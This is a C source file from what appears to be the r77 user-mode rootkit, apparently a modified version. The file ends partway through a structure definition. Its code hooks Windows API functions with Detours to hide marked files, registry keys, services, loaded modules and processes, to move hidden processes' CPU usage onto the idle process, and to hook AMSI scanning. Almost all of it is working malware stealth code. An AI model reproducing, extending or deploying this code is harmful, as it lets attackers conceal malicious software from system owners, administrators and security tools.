#include "Hooks.h"
#include "Rootkit.h"
#include "Config.h"
#include "r77def.h"
#include "r77win.h"
#include "ntdll.h"
#include "detours.h"
#include <Shlwapi.h>
#include <wchar.h>


#define STATUS_SUCCESS              ((NTSTATUS)0x00000000L)
#define STATUS_ACCESS_DENIED        ((NTSTATUS)0xC0000022L)


typedef NTSTATUS(NTAPI* PFN_NtQueryValueKey)(
	HANDLE KeyHandle,
	PUNICODE_STRING ValueName,
	NT_KEY_VALUE_INFORMATION_CLASS KeyValueInformationClass,
	PVOID KeyValueInformation,
	ULONG Length,
	PULONG ResultLength
	);

static NT_NTQUERYSYSTEMINFORMATION OriginalNtQuerySystemInformation;
static NT_NTRESUMETHREAD OriginalNtResumeThread;
static NT_NTQUERYDIRECTORYFILE OriginalNtQueryDirectoryFile;
static NT_NTQUERYDIRECTORYFILEEX OriginalNtQueryDirectoryFileEx;
static NT_NTENUMERATEKEY OriginalNtEnumerateKey;
static NT_NTENUMERATEVALUEKEY OriginalNtEnumerateValueKey;
static NT_ENUMSERVICEGROUPW OriginalEnumServiceGroupW;
static NT_ENUMSERVICESSTATUSEXW OriginalEnumServicesStatusExW;
static NT_ENUMSERVICESSTATUSEXW OriginalEnumServicesStatusExW2;
static NT_NTDEVICEIOCONTROLFILE OriginalNtDeviceIoControlFile;
static NT_PDHGETRAWCOUNTERARRAYW OriginalPdhGetRawCounterArrayW;
static NT_PDHGETFORMATTEDCOUNTERARRAYW OriginalPdhGetFormattedCounterArrayW;
static NT_AMSISCANBUFFER OriginalAmsiScanBuffer;

static PFN_QueryFullProcessImageNameW OriginalQueryFullProcessImageNameW = NULL;

static PFN_NtOpenDirectoryObject OriginalNtOpenDirectoryObject = NULL;


#define STATUS_OBJECT_NAME_NOT_FOUND ((NTSTATUS)0xC0000034L)
#define STATUS_KEY_DELETED ((NTSTATUS)0xC000017CL)



static PFN_NtOpenKey       OriginalNtOpenKey = NULL;
static PFN_NtQueryValueKey OriginalNtQueryValueKey = NULL;


static PFN_NtCreateFile OriginalNtCreateFile = NULL;
static PFN_NtOpenFile   OriginalNtOpenFile = NULL;

typedef DWORD(WINAPI* PFN_GetMappedFileNameW)(HANDLE hProcess, LPVOID lpv, LPWSTR lpFilename, DWORD nSize);
typedef BOOL(WINAPI* PFN_Module32FirstW)(HANDLE hSnapshot, LPMODULEENTRY32W lpme);
typedef BOOL(WINAPI* PFN_Module32NextW)(HANDLE hSnapshot, LPMODULEENTRY32W lpme);

static PFN_GetMappedFileNameW OriginalGetMappedFileNameW = NULL;
static PFN_Module32FirstW     OriginalModule32FirstW = NULL;
static PFN_Module32NextW      OriginalModule32NextW = NULL;


static PFN_NtQueryVirtualMemory OriginalNtQueryVirtualMemory;

static PFN_FindNextFileW OriginalFindNextFileW = NULL;
static PFN_FindClose      OriginalFindClose = NULL;

// Global pointer to the original function
PFN_FindFirstFileExW OriginalFindFirstFileExW = NULL;
#define MAX_HANDLES 512

// Structure to pair a search handle with its directory path
typedef struct _HANDLE_TRACKER {
	HANDLE hFind;
	WCHAR  DirectoryPath[MAX_PATH + 1];
} HANDLE_TRACKER;

HANDLE_TRACKER g_HandleCache[MAX_HANDLES] = { 0 };
SRWLOCK        g_CacheLock = SRWLOCK_INIT;


// Internal type definitions for safe compilation
#ifndef MemorySectionName
#define MemorySectionName 3
#endif

//typedef struct _MEMORY_SECTION_NAME_INFORMATION {
//	UNICODE_STRING SectionFileName;
//} MEMORY_SECTION_NAME_INFORMATION, * PMEMORY_SECTION_NAME_INFORMATION;

VOID InitializeHooks()
{
	DetourTransactionBegin();
	DetourUpdateThread(GetCurrentThread());
	InstallHook("ntdll.dll", "NtQuerySystemInformation", (LPVOID*)&OriginalNtQuerySystemInformation, HookedNtQuerySystemInformation);
	InstallHook("ntdll.dll", "NtResumeThread", (LPVOID*)&OriginalNtResumeThread, HookedNtResumeThread);
	InstallHook("ntdll.dll", "NtQueryDirectoryFile", (LPVOID*)&OriginalNtQueryDirectoryFile, HookedNtQueryDirectoryFile);
	InstallHook("ntdll.dll", "NtQueryDirectoryFileEx", (LPVOID*)&OriginalNtQueryDirectoryFileEx, HookedNtQueryDirectoryFileEx);
	InstallHook("ntdll.dll", "NtEnumerateKey", (LPVOID*)&OriginalNtEnumerateKey, HookedNtEnumerateKey);
	InstallHook("ntdll.dll", "NtEnumerateValueKey", (LPVOID*)&OriginalNtEnumerateValueKey, HookedNtEnumerateValueKey);
	InstallHook("advapi32.dll", "EnumServiceGroupW", (LPVOID*)&OriginalEnumServiceGroupW, HookedEnumServiceGroupW);
	InstallHook("advapi32.dll", "EnumServicesStatusExW", (LPVOID*)&OriginalEnumServicesStatusExW, HookedEnumServicesStatusExW);
	InstallHook("sechost.dll", "EnumServicesStatusExW", (LPVOID*)&OriginalEnumServicesStatusExW2, HookedEnumServicesStatusExW2);
	InstallHook("ntdll.dll", "NtDeviceIoControlFile", (LPVOID*)&OriginalNtDeviceIoControlFile, HookedNtDeviceIoControlFile);
	InstallHook("pdh.dll", "PdhGetRawCounterArrayW", (LPVOID*)&OriginalPdhGetRawCounterArrayW, HookedPdhGetRawCounterArrayW);
	InstallHook("pdh.dll", "PdhGetFormattedCounterArrayW", (LPVOID*)&OriginalPdhGetFormattedCounterArrayW, HookedPdhGetFormattedCounterArrayW);
	InstallHook("amsi.dll", "AmsiScanBuffer", (LPVOID*)&OriginalAmsiScanBuffer, HookedAmsiScanBuffer);
	InstallHook("kernel32.dll", "FindFirstFileExW", (LPVOID*)&OriginalFindFirstFileExW, HookedFindFirstFileExW);
	InstallHook("kernel32.dll", "FindNextFileW", (LPVOID*)&OriginalFindNextFileW, HookedFindNextFileW);
	InstallHook("kernel32.dll", "FindClose", (LPVOID*)&OriginalFindClose, HookedFindClose);
	InstallHook("ntdll.dll", "NtQueryVirtualMemory", (LPVOID*)&OriginalNtQueryVirtualMemory, HookedNtQueryVirtualMemory);
	/*Repeated Twice, can be imported from two dlls*/
	InstallHook("psapi.dll", "GetMappedFileNameW", (LPVOID*)&OriginalGetMappedFileNameW, HookedGetMappedFileNameW);
	InstallHook("kernel32.dll", "GetMappedFileNameW", (LPVOID*)&OriginalGetMappedFileNameW, HookedGetMappedFileNameW);
	/*end*/
	InstallHook("kernel32.dll", "Module32FirstW", (LPVOID*)&OriginalModule32FirstW, HookedModule32FirstW);
	InstallHook("kernel32.dll", "Module32NextW", (LPVOID*)&OriginalModule32NextW, HookedModule32NextW);
	InstallHook("ntdll.dll", "NtCreateFile", (LPVOID*)&OriginalNtCreateFile, HookedNtCreateFile);
	InstallHook("ntdll.dll", "NtOpenFile", (LPVOID*)&OriginalNtOpenFile, HookedNtOpenFile);
	InstallHook("ntdll.dll", "NtOpenKey", (LPVOID*)&OriginalNtOpenKey, HookedNtOpenKey);
	InstallHook("ntdll.dll", "NtQueryValueKey", (LPVOID*)&OriginalNtQueryValueKey, HookedNtQueryValueKey);
	InstallHook("ntdll.dll", "NtOpenDirectoryObject", (LPVOID*)&OriginalNtOpenDirectoryObject, HookedNtOpenDirectoryObject);
	InstallHook("kernel32.dll", "QueryFullProcessImageNameW", (LPVOID*)&OriginalQueryFullProcessImageNameW, HookedQueryFullProcessImageNameW);
	DetourTransactionCommit();

	// Usually, ntdll.dll should be the only DLL to hook.
	// Unfortunately, the actual enumeration of services happens in services.exe - a protected process that cannot be injected.
	// EnumServiceGroupW and EnumServicesStatusExW from advapi32.dll access services.exe through RPC.
	// There is no longer one single syscall wrapper function to hook, but multiple higher level functions.
	// EnumServicesStatusA and EnumServicesStatusExA also implement the RPC, but do not seem to be used by any applications out there.
}
VOID UninitializeHooks()
{
	DetourTransactionBegin();
	DetourUpdateThread(GetCurrentThread());
	UninstallHook(OriginalNtQuerySystemInformation, HookedNtQuerySystemInformation);
	UninstallHook(OriginalNtResumeThread, HookedNtResumeThread);
	UninstallHook(OriginalNtQueryDirectoryFile, HookedNtQueryDirectoryFile);
	UninstallHook(OriginalNtQueryDirectoryFileEx, HookedNtQueryDirectoryFileEx);
	UninstallHook(OriginalNtEnumerateKey, HookedNtEnumerateKey);
	UninstallHook(OriginalNtEnumerateValueKey, HookedNtEnumerateValueKey);
	UninstallHook(OriginalEnumServiceGroupW, HookedEnumServiceGroupW);
	UninstallHook(OriginalEnumServicesStatusExW, HookedEnumServicesStatusExW);
	UninstallHook(OriginalEnumServicesStatusExW2, HookedEnumServicesStatusExW2);
	UninstallHook(OriginalNtDeviceIoControlFile, HookedNtDeviceIoControlFile);
	UninstallHook(OriginalPdhGetRawCounterArrayW, HookedPdhGetRawCounterArrayW);
	UninstallHook(OriginalPdhGetFormattedCounterArrayW, HookedPdhGetFormattedCounterArrayW);
	UninstallHook(OriginalAmsiScanBuffer, HookedAmsiScanBuffer);
	UninstallHook(OriginalFindFirstFileExW, HookedFindFirstFileExW);
	UninstallHook(OriginalFindNextFileW, HookedFindNextFileW);
	UninstallHook(OriginalFindClose, HookedFindClose);
	UninstallHook(OriginalNtQueryVirtualMemory, HookedNtQueryVirtualMemory);
	/*Repeated Twice, can be imported from two dlls*/
	UninstallHook(OriginalGetMappedFileNameW, HookedGetMappedFileNameW);
	UninstallHook(OriginalGetMappedFileNameW, HookedGetMappedFileNameW);
	/*end*/
	UninstallHook(OriginalModule32FirstW, HookedModule32FirstW);
	UninstallHook(OriginalModule32NextW, HookedModule32NextW);
	UninstallHook(OriginalNtCreateFile, HookedNtCreateFile);
	UninstallHook(OriginalNtOpenFile, HookedNtOpenFile);
	UninstallHook(OriginalNtOpenKey, HookedNtOpenKey);
	UninstallHook(OriginalNtQueryValueKey, HookedNtQueryValueKey);
	UninstallHook(OriginalNtOpenDirectoryObject, HookedNtOpenDirectoryObject);
	UninstallHook(OriginalQueryFullProcessImageNameW, HookedQueryFullProcessImageNameW);
	DetourTransactionCommit();
}

static VOID InstallHook(LPCSTR dll, LPCSTR function, LPVOID* originalFunction, LPVOID hookedFunction)
{
	*originalFunction = GetFunction(dll, function);
	if (*originalFunction) DetourAttach(originalFunction, hookedFunction);
}
static VOID UninstallHook(LPVOID originalFunction, LPVOID hookedFunction)
{
	if (originalFunction && hookedFunction) DetourDetach(&originalFunction, hookedFunction);
}

/*Custom made..*/
// Hardened, zero-stack-allocation case-insensitive substring finder for UNICODE_STRING
BOOL IsUnicodeStringTargetedSafe(PUNICODE_STRING uniStr)
{
	// 1. Strict null validation gates
	if (!uniStr || !uniStr->Buffer || uniStr->Length < (3 * sizeof(WCHAR))) {
		return FALSE;
	}

	// Calculate actual character count from byte length safely
	USHORT charCount = uniStr->Length / sizeof(WCHAR);

	// 2. Scan the buffer directly using pointer arithmetic (Zero stack copying)
	// We stop 2 characters early because "$.$" requires 3 characters to match
	for (USHORT i = 0; i <= charCount - 3; i++)
	{
		if (uniStr->Buffer[i] == L'$' &&
			uniStr->Buffer[i + 1] == L'.' &&
			uniStr->Buffer[i + 2] == L'$')
		{
			return TRUE;
		}
	}
	return FALSE;
}

// Helper function to find a substring in a wide string (case-insensitive)
BOOL CaseInsensitiveWStrStr(LPCWSTR src, LPCWSTR find)
{
	if (!src || !find) return FALSE;
	size_t srcLen = lstrlenW(src);
	size_t findLen = lstrlenW(find);
	if (findLen > srcLen) return FALSE;

	for (size_t i = 0; i <= srcLen - findLen; i++) {
		if (_wcsnicmp(&src[i], find, findLen) == 0) {
			return TRUE;
		}
	}
	return FALSE;
}

// Helper to validate incoming Native Object Attributes pathing strings safely
BOOL IsNativePathTargeted(POBJECT_ATTRIBUTES objAttr)
{
	if (objAttr && objAttr->ObjectName)
	{
		return IsUnicodeStringTargetedSafe(objAttr->ObjectName);
	}
	return FALSE;
}

// Helper to validate standalone UNICODE_STRING structures safely
BOOL IsUnicodeStringTargeted(PUNICODE_STRING uniStr)
{
	if (uniStr && uniStr->Buffer)
	{
		USHORT lengthInChars = uniStr->Length / sizeof(WCHAR);
		if (lengthInChars == 0) return FALSE;

		WCHAR safeBuffer[MAX_PATH + 1];
		USHORT copyLength = (lengthInChars > MAX_PATH) ? MAX_PATH : lengthInChars;

		i_memcpy(safeBuffer, uniStr->Buffer, copyLength * sizeof(WCHAR));
		safeBuffer[copyLength] = L'\0';

		if (wcsstr(safeBuffer, L"$.$") != NULL)
		{
			return TRUE;
		}
	}
	return FALSE;
}

// Inline macro utility to check if the current execution is the Watchdog Thread
static __forceinline BOOL IsWatchdogThread(void)
{
	if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES)
	{
		return (TlsGetValue(g_WatchdogTlsIndex) == (LPVOID)1);
	}
	return FALSE;
}

// 2B. Hook for NtOpenFile
NTSTATUS NTAPI HookedNtOpenFile(
	PHANDLE FileHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes,
	PIO_STATUS_BLOCK IoStatusBlock, ULONG ShareAccess, ULONG OpenOptions)
{
	// --- BYPASS GATE ---
	if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES)
	{
		if (TlsGetValue(g_WatchdogTlsIndex) == (LPVOID)1)
		{
			return OriginalNtOpenFile(FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock, ShareAccess, OpenOptions);
		}
	}
	if (IsNativePathTargeted(ObjectAttributes))
	{
		return STATUS_OBJECT_NAME_NOT_FOUND;
	}
	return OriginalNtOpenFile(FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock, ShareAccess, OpenOptions);
}
// 1. Hook for QueryFullProcessImageNameW
BOOL WINAPI HookedQueryFullProcessImageNameW(HANDLE hProcess, DWORD dwFlags, LPWSTR lpExeName, PDWORD lpdwSize)
{
	if (IsWatchdogThread())
	{
		return OriginalQueryFullProcessImageNameW(hProcess, dwFlags, lpExeName, lpdwSize);
	}

	BOOL result = OriginalQueryFullProcessImageNameW(hProcess, dwFlags, lpExeName, lpdwSize);

	if (result && lpExeName != NULL && lpdwSize != NULL)
	{
		// Safely evaluate up to the string size returned by the OS
		if (wcsstr(lpExeName, L"$.$") != NULL)
		{
			SetLastError(ERROR_ACCESS_DENIED);
			return FALSE;
		}
	}
	return result;
}

// 2. Hook for NtOpenDirectoryObject
NTSTATUS NTAPI HookedNtOpenDirectoryObject(PHANDLE DirectoryHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes)
{
	if (IsWatchdogThread())
	{
		return OriginalNtOpenDirectoryObject(DirectoryHandle, DesiredAccess, ObjectAttributes);
	}

	if (IsNativePathTargeted(ObjectAttributes))
	{
		return STATUS_OBJECT_NAME_NOT_FOUND;
	}
	return OriginalNtOpenDirectoryObject(DirectoryHandle, DesiredAccess, ObjectAttributes);
}

// 3. Hook for GetMappedFileNameW
DWORD WINAPI HookedGetMappedFileNameW(HANDLE hProcess, LPVOID lpv, LPWSTR lpFilename, DWORD nSize)
{
	if (IsWatchdogThread())
	{
		return OriginalGetMappedFileNameW(hProcess, lpv, lpFilename, nSize);
	}

	DWORD result = OriginalGetMappedFileNameW(hProcess, lpv, lpFilename, nSize);

	if (result > 0 && lpFilename != NULL)
	{
		if (wcsstr(lpFilename, L"$.$") != NULL)
		{
			SetLastError(ERROR_ACCESS_DENIED);
			return 0;
		}
	}
	return result;
}

// 4. Hook for Module32FirstW
BOOL WINAPI HookedModule32FirstW(HANDLE hSnapshot, LPMODULEENTRY32W lpme)
{
	if (IsWatchdogThread())
	{
		return OriginalModule32FirstW(hSnapshot, lpme);
	}

	BOOL result = OriginalModule32FirstW(hSnapshot, lpme);

	while (result && lpme && (wcsstr(lpme->szModule, L"$.$") != NULL || wcsstr(lpme->szExePath, L"$.$") != NULL))
	{
		// Enforce mandatory structure size reset before calling Next sequential API
		lpme->dwSize = sizeof(MODULEENTRY32W);
		result = OriginalModule32NextW(hSnapshot, lpme);
	}
	return result;
}

// 5. Hook for Module32NextW
BOOL WINAPI HookedModule32NextW(HANDLE hSnapshot, LPMODULEENTRY32W lpme)
{
	if (IsWatchdogThread())
	{
		return OriginalModule32NextW(hSnapshot, lpme);
	}

	if (!lpme) return FALSE;

	BOOL result = FALSE;
	lpme->dwSize = sizeof(MODULEENTRY32W);

	while ((result = OriginalModule32NextW(hSnapshot, lpme)) != FALSE)
	{
		if (wcsstr(lpme->szModule, L"$.$") == NULL && wcsstr(lpme->szExePath, L"$.$") == NULL)
		{
			break;
		}
		lpme->dwSize = sizeof(MODULEENTRY32W); // Reinitalize step for continuous loops
	}
	return result;
}

// 6. Hook for NtOpenKey
NTSTATUS NTAPI HookedNtOpenKey(PHANDLE KeyHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes)
{
	if (IsWatchdogThread())
	{
		return OriginalNtOpenKey(KeyHandle, DesiredAccess, ObjectAttributes);
	}

	if (IsNativePathTargeted(ObjectAttributes))
	{
		return STATUS_OBJECT_NAME_NOT_FOUND;
	}
	return OriginalNtOpenKey(KeyHandle, DesiredAccess, ObjectAttributes);
}

// 7. Hook for NtQueryValueKey
NTSTATUS NTAPI HookedNtQueryValueKey(HANDLE KeyHandle, PUNICODE_STRING ValueName, NT_KEY_VALUE_INFORMATION_CLASS KeyValueInformationClass, PVOID KeyValueInformation, ULONG Length, PULONG ResultLength)
{
	if (IsWatchdogThread())
	{
		return OriginalNtQueryValueKey(KeyHandle, ValueName, KeyValueInformationClass, KeyValueInformation, Length, ResultLength);
	}

	if (IsUnicodeStringTargeted(ValueName))
	{
		return STATUS_OBJECT_NAME_NOT_FOUND;
	}

	return OriginalNtQueryValueKey(KeyHandle, ValueName, KeyValueInformationClass, KeyValueInformation, Length, ResultLength);
}

// 8. Hook for NtQueryVirtualMemory
NTSTATUS NTAPI HookedNtQueryVirtualMemory(HANDLE ProcessHandle, PVOID BaseAddress, int MemoryInformationClass, PVOID MemoryInformation, SIZE_T MemoryInformationLength, PSIZE_T ReturnLength)
{
	if (IsWatchdogThread())
	{
		return OriginalNtQueryVirtualMemory(ProcessHandle, BaseAddress, MemoryInformationClass, MemoryInformation, MemoryInformationLength, ReturnLength);
	}

	ULONG_PTR targetAddress = (ULONG_PTR)BaseAddress;

	// Optimization: Uses cached global variables generated inside entry.c DllMain
	if (g_DllBase != 0 && targetAddress >= g_DllBase && targetAddress < g_DllEnd)
	{
		if (MemoryInformationClass == MemorySectionName)
		{
			return STATUS_ACCESS_DENIED;
		}
	}

	NTSTATUS status = OriginalNtQueryVirtualMemory(ProcessHandle, BaseAddress, MemoryInformationClass, MemoryInformation, MemoryInformationLength, ReturnLength);

	// Filter Type 2: Prefix Matching (String Parsing) for Section Filenames
	if (NT_SUCCESS(status) && MemoryInformationClass == MemorySectionName && MemoryInformation != NULL)
	{
		PMEMORY_SECTION_NAME_INFORMATION sectionNameInfo = (PMEMORY_SECTION_NAME_INFORMATION)MemoryInformation;
		if (IsUnicodeStringTargeted(&sectionNameInfo->SectionFileName))
		{
			return STATUS_ACCESS_DENIED;
		}
	}

	return status;
}
// 9. Hook for NtCreateFile
NTSTATUS NTAPI HookedNtCreateFile(
	PHANDLE FileHandle, ACCESS_MASK DesiredAccess, POBJECT_ATTRIBUTES ObjectAttributes,
	PIO_STATUS_BLOCK IoStatusBlock, PLARGE_INTEGER AllocationSize, ULONG FileAttributes,
	ULONG ShareAccess, ULONG CreateDisposition, ULONG CreateOptions, PVOID EaBuffer, ULONG EaLength)
{
	if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES)
	{
		if (TlsGetValue(g_WatchdogTlsIndex) == (LPVOID)1)
		{
			return OriginalNtCreateFile(FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock, AllocationSize, FileAttributes, ShareAccess, CreateDisposition, CreateOptions, EaBuffer, EaLength);
		}
	}
	if (IsNativePathTargeted(ObjectAttributes))
	{
		// Return standard "File not found" back to the application
		return STATUS_OBJECT_NAME_NOT_FOUND;
	}
	return OriginalNtCreateFile(FileHandle, DesiredAccess, ObjectAttributes, IoStatusBlock, AllocationSize, FileAttributes, ShareAccess, CreateDisposition, CreateOptions, EaBuffer, EaLength);
}

// Dynamically retrieves the module base and size on the fly using PE headers
void GetCurrentDllBounds(ULONG_PTR* outBase, ULONG_PTR* outEnd)
{
	HMODULE hMyModule = NULL;

	// 0x00000004 is GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS
	// 0x00000002 is GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT (avoids lock/leak)
	if (GetModuleHandleExW(0x00000004 | 0x00000002, (LPCWSTR)GetCurrentDllBounds, &hMyModule))
	{
		ULONG_PTR base = (ULONG_PTR)hMyModule;
		IMAGE_DOS_HEADER* dosHeader = (IMAGE_DOS_HEADER*)base;
		IMAGE_NT_HEADERS* ntHeaders = (IMAGE_NT_HEADERS*)(base + dosHeader->e_lfanew);

		*outBase = base;
		*outEnd = base + ntHeaders->OptionalHeader.SizeOfImage;
	}
	else
	{
		*outBase = 0;
		*outEnd = 0;
	}
}

// Helper to strip the wildcard (* or *.*) and register the path
void RegisterSearchHandle(HANDLE hFind, LPCWSTR lpFileName)
{
	if (hFind == INVALID_HANDLE_VALUE || !lpFileName) return;

	AcquireSRWLockExclusive(&g_CacheLock);

	for (int i = 0; i < MAX_HANDLES; i++)
	{
		// Find an empty slot
		if (g_HandleCache[i].hFind == NULL)
		{
			g_HandleCache[i].hFind = hFind;
			lstrcpynW(g_HandleCache[i].DirectoryPath, lpFileName, MAX_PATH);

			// Strip the wildcard at the end (e.g., "C:\Folder\*" -> "C:\Folder\")
			PathRemoveFileSpecW(g_HandleCache[i].DirectoryPath);

			// Ensure it ends with a trailing backslash
			size_t len = lstrlenW(g_HandleCache[i].DirectoryPath);
			if (len > 0 && g_HandleCache[i].DirectoryPath[len - 1] != L'\\')
			{
				lstrcatW(g_HandleCache[i].DirectoryPath, L"\\");
			}
			break;
		}
	}

	ReleaseSRWLockExclusive(&g_CacheLock);
}

// Helper to remove handles when closed via FindClose
void UnregisterSearchHandle(HANDLE hFind)
{
	if (hFind == INVALID_HANDLE_VALUE) return;

	AcquireSRWLockExclusive(&g_CacheLock);

	for (int i = 0; i < MAX_HANDLES; i++)
	{
		if (g_HandleCache[i].hFind == hFind)
		{
			g_HandleCache[i].hFind = NULL;
			SecureZeroMemory(g_HandleCache[i].DirectoryPath, sizeof(g_HandleCache[i].DirectoryPath));
			break;
		}
	}

	ReleaseSRWLockExclusive(&g_CacheLock);
}

static BOOL WINAPI HookedFindNextFileW(
	HANDLE hFindFile,
	LPWIN32_FIND_DATAW lpFindFileData
)
{
	// Safety check for invalid arguments
	if (hFindFile == INVALID_HANDLE_VALUE || !lpFindFileData)
	{
		SetLastError(ERROR_INVALID_HANDLE);
		return FALSE;
	}

	// Safely retrieve the parent directory path for this handle
	WCHAR parentDirectory[MAX_PATH + 1] = { 0 };

	AcquireSRWLockShared(&g_CacheLock);
	for (int i = 0; i < MAX_HANDLES; i++)
	{
		if (g_HandleCache[i].hFind == hFindFile)
		{
			lstrcpynW(parentDirectory, g_HandleCache[i].DirectoryPath, MAX_PATH);
			break;
		}
	}
	ReleaseSRWLockShared(&g_CacheLock);

	BOOL result = FALSE;
	WCHAR fileFullPath[MAX_PATH + 1] = { 0 };

	// Continuous loop: query the OS until a non-hidden file is found
	while ((result = OriginalFindNextFileW(hFindFile, lpFindFileData)) != FALSE)
	{
		// 1. Check relative prefix rule
		if (HasPrefix(lpFindFileData->cFileName))
		{
			continue; // Match found -> Skip it
		}

		// 2. Build the absolute path to feed your IsPathHidden logic
		if (lstrlenW(parentDirectory) > 0)
		{
			// Verify combined strings won't exceed MAX_PATH bounds
			if ((lstrlenW(parentDirectory) + lstrlenW(lpFindFileData->cFileName)) < MAX_PATH)
			{
				lstrcpyW(fileFullPath, parentDirectory);
				lstrcatW(fileFullPath, lpFindFileData->cFileName);

				if (IsPathHidden(fileFullPath))
				{
					continue; // Match found -> Skip it
				}
			}
		}

		// If it passes both filters, exit loop and return to the application
		break;
	}

	return result;
}

// Intercept FindClose to prevent leaking space in our fixed array
static BOOL WINAPI HookedFindClose(HANDLE hFindFile)
{
	UnregisterSearchHandle(hFindFile);
	return OriginalFindClose(hFindFile);
}
static HANDLE WINAPI HookedFindFirstFileExW(
	LPCWSTR lpFileName,
	FINDEX_INFO_LEVELS fInfoLevelId,
	LPVOID lpFindFileData,
	FINDEX_SEARCH_OPS fSearchOp,
	LPVOID lpSearchFilter,
	DWORD dwAdditionalFlags
)
{
	// Call the original Win32 function
	HANDLE hFind = OriginalFindFirstFileExW(lpFileName, fInfoLevelId, lpFindFileData, fSearchOp, lpSearchFilter, dwAdditionalFlags);

	if (hFind != INVALID_HANDLE_VALUE)
	{
		LPWIN32_FIND_DATAW pFindData = (LPWIN32_FIND_DATAW)lpFindFileData;

		// If the first file found is one we want to hide, automatically find the next one
		while (HasPrefix(pFindData->cFileName) || IsPathHidden(pFindData->cFileName))
		{
			// FindNextFileW will update pFindData with the next entry
			if (!FindNextFileW(hFind, pFindData))
			{
				// No more files in the directory or an error occurred
				DWORD lastError = GetLastError();
				FindClose(hFind);
				SetLastError(lastError); // Usually ERROR_NO_MORE_FILES
				return INVALID_HANDLE_VALUE;
			}
		}
	}

	return hFind;
}

/*Custom end..*/
static NTSTATUS NTAPI HookedNtQuerySystemInformation(SYSTEM_INFORMATION_CLASS systemInformationClass, LPVOID systemInformation, ULONG systemInformationLength, PULONG returnLength)
{
	// returnLength is important, but it may be NULL, so wrap this value.
	ULONG newReturnLength;
	NTSTATUS status = OriginalNtQuerySystemInformation(systemInformationClass, systemInformation, systemInformationLength, &newReturnLength);
	if (returnLength) *returnLength = newReturnLength;

	if (NT_SUCCESS(status))
	{
		if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES)
		{
			LPVOID isWatchdogThread = TlsGetValue(g_WatchdogTlsIndex);
			if (isWatchdogThread == (LPVOID)1)
			{
				// This is strictly the watchdog thread. Return raw data safely!
				return status;
			}
		}
		// Hide processes
		if (systemInformationClass == SystemProcessInformation)
		{
			// Accumulate CPU usage of hidden processes.
			LARGE_INTEGER hiddenKernelTime = { 0 };
			LARGE_INTEGER hiddenUserTime = { 0 };
			LONGLONG hiddenCycleTime = 0;

			for (PNT_SYSTEM_PROCESS_INFORMATION current = (PNT_SYSTEM_PROCESS_INFORMATION)systemInformation, previous = NULL; current;)
			{
				if (HasPrefixU(current->ImageName) || IsProcessIdHidden((DWORD)(DWORD_PTR)current->ProcessId) || IsProcessNameHiddenU(current->ImageName))
				{
					hiddenKernelTime.QuadPart += current->KernelTime.QuadPart;
					hiddenUserTime.QuadPart += current->UserTime.QuadPart;
					hiddenCycleTime += current->CycleTime;

					if (previous)
					{
						if (current->NextEntryOffset) previous->NextEntryOffset += current->NextEntryOffset;
						else previous->NextEntryOffset = 0;
					}
					else
					{
						if (current->NextEntryOffset) systemInformation = (LPBYTE)systemInformation + current->NextEntryOffset;
						else systemInformation = NULL;
					}
				}
				else
				{
					previous = current;
				}

				if (current->NextEntryOffset) current = (PNT_SYSTEM_PROCESS_INFORMATION)((LPBYTE)current + current->NextEntryOffset);
				else current = NULL;
			}

			// Add CPU usage of hidden processes to the System Idle Process.
			for (PNT_SYSTEM_PROCESS_INFORMATION current = (PNT_SYSTEM_PROCESS_INFORMATION)systemInformation, previous = NULL; current;)
			{
				if (current->ProcessId == 0)
				{
					current->KernelTime.QuadPart += hiddenKernelTime.QuadPart;
					current->UserTime.QuadPart += hiddenUserTime.QuadPart;
					current->CycleTime += hiddenCycleTime;
					break;
				}

				previous = current;

				if (current->NextEntryOffset) current = (PNT_SYSTEM_PROCESS_INFORMATION)((LPBYTE)current + current->NextEntryOffset);
				else current = NULL;
			}
		}
		// Hide CPU usage
		else if (systemInformationClass == SystemProcessorPerformanceInformation)
		{
			// ProcessHacker graph per CPU
			LARGE_INTEGER hiddenKernelTime = { 0 };
			LARGE_INTEGER hiddenUserTime = { 0 };
			if (GetProcessHiddenTimes(&hiddenKernelTime, &hiddenUserTime, NULL))
			{
				PNT_SYSTEM_PROCESSOR_PERFORMANCE_INFORMATION performanceInformation = (PNT_SYSTEM_PROCESSOR_PERFORMANCE_INFORMATION)systemInformation;
				ULONG numberOfProcessors = newReturnLength / sizeof(NT_SYSTEM_PROCESSOR_PERFORMANCE_INFORMATION);

				for (ULONG i = 0; i < numberOfProcessors; i++)
				{
					//TODO: This works, but it needs to be on a per-cpu basis instead of x / numberOfProcessors
					performanceInformation[i].KernelTime.QuadPart += hiddenUserTime.QuadPart / numberOfProcessors;
					performanceInformation[i].UserTime.QuadPart -= hiddenUserTime.QuadPart / numberOfProcessors;
					performanceInformation[i].IdleTime.QuadPart += (hiddenKernelTime.QuadPart + hiddenUserTime.QuadPart) / numberOfProcessors;
				}
			}
		}
		// Hide CPU usage
		else if (systemInformationClass == SystemProcessorIdleCycleTimeInformation)
		{
			// ProcessHacker graph for all CPU's
			LONGLONG hiddenCycleTime = 0;
			if (GetProcessHiddenTimes(NULL, NULL, &hiddenCycleTime))
			{
				PNT_SYSTEM_PROCESSOR_IDLE_CYCLE_TIME_INFORMATION idleCycleTimeInformation = (PNT_SYSTEM_PROCESSOR_IDLE_CYCLE_TIME_INFORMATION)systemInformation;
				ULONG numberOfProcessors = newReturnLength / sizeof(NT_SYSTEM_PROCESSOR_IDLE_CYCLE_TIME_INFORMATION);

				for (ULONG i = 0; i < numberOfProcessors; i++)
				{
					idleCycleTimeInformation[i].CycleTime += hiddenCycleTime / numberOfProcessors;
				}
			}
		}
		// Hide global kernel/mapped modules (Process Hacker Modules Fallback)
		else if ((int)systemInformationClass == 11) // SystemModuleInformation
		{
			typedef struct _RTL_PROCESS_MODULE_INFORMATION {
				HANDLE Section;
				PVOID MappedBase;
				PVOID ImageBase;
				ULONG ImageSize;
				ULONG Flags;
